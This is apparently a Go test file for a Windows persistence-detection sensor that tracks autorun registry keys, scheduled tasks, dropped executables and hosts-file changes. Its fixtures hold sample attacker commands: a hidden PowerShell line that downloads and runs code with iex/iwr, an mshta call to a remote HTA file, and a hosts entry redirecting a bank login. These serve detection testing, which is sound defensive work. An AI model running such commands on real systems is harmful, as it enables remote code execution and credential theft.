package main

import (
	"errors"
	"strings"
	"testing"
	"time"
)

func envFor(values map[string]string) func(string) string {
	return func(name string) string { return values[name] }
}

func TestResolveExecutable(t *testing.T) {
	env := envFor(map[string]string{"SystemRoot": `C:\Windows`, "ProgramFiles": `C:\Program Files`, "APPDATA": `C:\Users\bob\AppData\Roaming`})

	cases := map[string]string{
		`"C:\Program Files\Zoom\bin\Zoom.exe" --autostart`: `C:\Program Files\Zoom\bin\Zoom.exe`,
		`C:\Program Files\Some App\app.exe /background`:    `C:\Program Files\Some App\app.exe`,
		`%APPDATA%\svc\updater.exe -q`:                     `C:\Users\bob\AppData\Roaming\svc\updater.exe`,
		`%SystemRoot%\system32\svchost.exe -k netsvcs -p`:  `C:\Windows\system32\svchost.exe`,
		`\SystemRoot\System32\drivers\evil.sys`:            `C:\Windows\System32\drivers\evil.sys`,
		`system32\DRIVERS\ndis.sys`:                        `C:\Windows\system32\DRIVERS\ndis.sys`,
		`\??\C:\Windows\system32\drivers\x.sys`:            `C:\Windows\system32\drivers\x.sys`,
		`rundll32.exe C:\Users\Public\x.dll,Start`:         `rundll32.exe`,
		`powershell.exe -nop -w hidden -enc SQBFAFgA`:      `powershell.exe`,
		`%ProgramFiles%\Windows Defender\MSASCuiL.exe`:     `C:\Program Files\Windows Defender\MSASCuiL.exe`,
	}
	for command, want := range cases {
		if got := resolveExecutable(command, env); got != want {
			t.Errorf("resolveExecutable(%q) = %q, want %q", command, got, want)
		}
	}
	if resolveExecutable("   ", env) != "" {
		t.Error("an empty command has no executable")
	}
}

func utf16Task(text string) []byte {
	raw := []byte{0xFF, 0xFE}
	for _, r := range text {
		raw = append(raw, byte(r), byte(r>>8))
	}
	return raw
}

func TestTaskFilesAreReadLikeTaskScheduler(t *testing.T) {
	xmlText := `<?xml version="1.0" encoding="UTF-16"?><Task><Actions Context="Author"><Exec>` +
		`<Command>powershell.exe</Command><Arguments>-nop -w hidden -c &quot;iex (iwr http://x/a)&quot;</Arguments>` +
		`</Exec></Actions></Task>`
	action := taskAction(decodeTaskXML(utf16Task(xmlText)))
	if action != `powershell.exe -nop -w hidden -c "iex (iwr http://x/a)"` {
		t.Fatalf("action = %q", action)
	}

	com := `<Task><Actions><ComHandler><ClassId>{A6BA00FE-40E8-477C-B713-C64A14F18ADB}</ClassId></ComHandler></Actions></Task>`
	if got := taskAction(decodeTaskXML([]byte(com))); got != "ComHandler {A6BA00FE-40E8-477C-B713-C64A14F18ADB}" {
		t.Fatalf("COM task = %q", got)
	}
}

func TestHostsSnippetKeepsOnlyRealEntries(t *testing.T) {
	content := "# Copyright (c) Microsoft\r\n#\r\n# 127.0.0.1 localhost\r\n\r\n10.66.6.6  login.mybank.com\r\n"
	if got := hostsSnippet(content); got != "10.66.6.6  login.mybank.com" {
		t.Fatalf("snippet = %q", got)
	}
}

func TestHelpers(t *testing.T) {
	if !isUserSID("S-1-5-21-1004336348-1177238915-682003330-1001") || isUserSID("S-1-5-21-1-2-3-1001_Classes") || isUserSID("S-1-5-18") || isUserSID(".DEFAULT") {
		t.Fatal("isUserSID")
	}
	if !isDroppedExecutable(`C:\Users\Public\a.EXE`) || !isDroppedExecutable(`C:\PerfLogs\run.ps1`) || isDroppedExecutable(`C:\Users\Public\notes.txt`) {
		t.Fatal("isDroppedExecutable")
	}
}

// ---- the sensor -----------------------------------------------------------

type fakePersistence struct {
	scopes map[string][]persistenceItem
	order  []string
}

func (f *fakePersistence) sources() []persistenceSource {
	var sources []persistenceSource
	for _, scope := range f.order {
		scope := scope
		sources = append(sources, persistenceSource{Scope: scope, Items: func() ([]persistenceItem, error) {
			items, ok := f.scopes[scope]
			if !ok {
				return nil, errors.New("not there")
			}
			return items, nil
		}})
	}
	return sources
}

func newTestPersistence(t *testing.T, fake *fakePersistence, state *State) (*PersistenceSensor, chan Record) {
	out := make(chan Record, 50)
	return &PersistenceSensor{
		Out: out, State: state, Status: NewStatus(), Interval: time.Minute,
		Sources: fake.sources,
		Hash: func(path string) (string, error) {
			return "sha:" + strings.ToLower(baseName(path)), nil
		},
		Now: func() time.Time { return time.Date(2026, 12, 12, 10, 0, 0, 0, time.UTC) },
	}, out
}

func runKeyItem(name, command string) persistenceItem {
	return persistenceItem{
		Category: catRegistryAutorun, Path: `HKLM\Software\Microsoft\Windows\CurrentVersion\Run\` + name,
		Command: command, Fingerprint: command, Target: resolveExecutable(command, envFor(nil)),
	}
}

func TestExistingPersistenceIsLearnedNotReported(t *testing.T) {
	fake := &fakePersistence{order: []string{"win_autoruns:HKLM"}, scopes: map[string][]persistenceItem{
		"win_autoruns:HKLM": {runKeyItem("SecurityHealth", `%windir%\system32\SecurityHealthSystray.exe`)},
	}}
	sensor, out := newTestPersistence(t, fake, LoadState(t.TempDir()))

	sensor.Scan()
	if got := drain(out); len(got) != 0 {
		t.Fatalf("the first scan must only learn, got %d reports", len(got))
	}
}

func TestNewChangedAndRemovedAutorunsAreReportedWithAHash(t *testing.T) {
	fake := &fakePersistence{order: []string{"win_autoruns:HKLM"}, scopes: map[string][]persistenceItem{
		"win_autoruns:HKLM": {
			runKeyItem("SecurityHealth", `%windir%\system32\SecurityHealthSystray.exe`),
			runKeyItem("OldTool", `C:\Tools\old.exe`),
		},
	}}
	sensor, out := newTestPersistence(t, fake, LoadState(t.TempDir()))
	sensor.Scan()

	fake.scopes["win_autoruns:HKLM"] = []persistenceItem{
		runKeyItem("SecurityHealth", `C:\Users\Public\SecurityHealth.exe`), // hijacked
		runKeyItem("Updater", `"C:\Users\bob\AppData\Local\Temp\upd.exe" /silent`),
	}
	sensor.Scan()

	reports := map[string]map[string]any{}
	for _, record := range drain(out) {
		if record.Type != "persistence_change" {
			t.Fatalf("unexpected type %q", record.Type)
		}
		reports[record.Data["change"].(string)+":"+baseName(record.Data["path"].(string))] = record.Data
	}

	added := reports["added:Updater"]
	if added == nil || added["sha256"] != "sha:upd.exe" || added["category"] != catRegistryAutorun || added["platform"] != "windows" {
		t.Fatalf("added autorun wrong: %+v", added)
	}
	if added["target"] != `C:\Users\bob\AppData\Local\Temp\upd.exe` {
		t.Fatalf("target = %v", added["target"])
	}
	if changed := reports["modified:SecurityHealth"]; changed == nil || changed["command"] != `C:\Users\Public\SecurityHealth.exe` {
		t.Fatalf("changed autorun wrong: %+v", changed)
	}
	if removed := reports["removed:OldTool"]; removed == nil || removed["sha256"] != nil {
		t.Fatalf("removed autorun wrong: %+v", removed)
	}
}

func TestChangesMadeWhileTheAgentWasStoppedAreStillCaught(t *testing.T) {
	dir := t.TempDir()
	fake := &fakePersistence{order: []string{"win_tasks"}, scopes: map[string][]persistenceItem{
		"win_tasks": {{Category: catScheduledTask, Path: `\Microsoft\Windows\Defrag\ScheduledDefrag`, Command: "ComHandler {x}", Fingerprint: "ComHandler {x}"}},
	}}
	sensor, _ := newTestPersistence(t, fake, LoadState(dir))
	sensor.Scan()
	if err := sensor.State.Save(); err != nil {
		t.Fatal(err)
	}

	// The agent is stopped; an attacker adds a task; the agent starts again.
	fake.scopes["win_tasks"] = append(fake.scopes["win_tasks"], persistenceItem{
		Category: catScheduledTask, Path: `\Updater`, Command: "mshta.exe http://198.51.100.9/a.hta", Fingerprint: "mshta.exe http://198.51.100.9/a.hta",
	})
	restarted, out := newTestPersistence(t, fake, LoadState(dir))
	restarted.Scan()

	got := drain(out)
	if len(got) != 1 || got[0].Data["path"] != `\Updater` || got[0].Data["change"] != "added" {
		t.Fatalf("the task added while stopped was missed: %+v", got)
	}
}

func TestANewUserIsLearnedSilently(t *testing.T) {
	fake := &fakePersistence{order: []string{"win_autoruns:HKLM"}, scopes: map[string][]persistenceItem{
		"win_autoruns:HKLM": {},
	}}
	sensor, out := newTestPersistence(t, fake, LoadState(t.TempDir()))
	sensor.Scan()

	// Carol signs in for the first time; her hive brings OneDrive's autorun.
	fake.order = append(fake.order, "win_autoruns:S-1-5-21-1-2-3-1005")
	fake.scopes["win_autoruns:S-1-5-21-1-2-3-1005"] = []persistenceItem{
		runKeyItem("OneDrive", `"C:\Users\carol\AppData\Local\Microsoft\OneDrive\OneDrive.exe" /background`),
	}
	sensor.Scan()

	if got := drain(out); len(got) != 0 {
		t.Fatalf("a new profile's existing autoruns must not alarm: %+v", got)
	}
}

func TestDroppedFilesAndHostsGoToIntegrityReports(t *testing.T) {
	fake := &fakePersistence{order: []string{"win_dropped:public", "win_hosts"}, scopes: map[string][]persistenceItem{
		"win_dropped:public": {},
		"win_hosts":          {{Category: catHostsFile, Path: `C:\Windows\System32\drivers\etc\hosts`, Fingerprint: "a"}},
	}}
	sensor, out := newTestPersistence(t, fake, LoadState(t.TempDir()))
	sensor.Scan()

	fake.scopes["win_dropped:public"] = []persistenceItem{{
		Category: catDroppedFile, Path: `C:\Users\Public\invoice.pdf.exe`, Command: `C:\Users\Public\invoice.pdf.exe`,
		Target: `C:\Users\Public\invoice.pdf.exe`, Fingerprint: "1|1",
	}}
	fake.scopes["win_hosts"] = []persistenceItem{{
		Category: catHostsFile, Path: `C:\Windows\System32\drivers\etc\hosts`, Fingerprint: "b", Snippet: "10.66.6.6 login.mybank.com",
	}}
	sensor.Scan()

	got := drain(out)
	if len(got) != 2 {
		t.Fatalf("got %d reports", len(got))
	}
	for _, record := range got {
		if record.Type != "file_integrity_change" {
			t.Fatalf("type = %q", record.Type)
		}
		if record.Data["category"] == catHostsFile && record.Data["snippet"] != "10.66.6.6 login.mybank.com" {
			t.Fatalf("hosts snippet missing: %+v", record.Data)
		}
	}
}

func TestMissingSourcesAreNotChanges(t *testing.T) {
	fake := &fakePersistence{order: []string{"win_dropped:perflogs"}, scopes: map[string][]persistenceItem{}}
	sensor, out := newTestPersistence(t, fake, LoadState(t.TempDir()))
	sensor.Scan()
	sensor.Scan()
	if got := drain(out); len(got) != 0 {
		t.Fatalf("a folder that does not exist reported %d changes", len(got))
	}
}
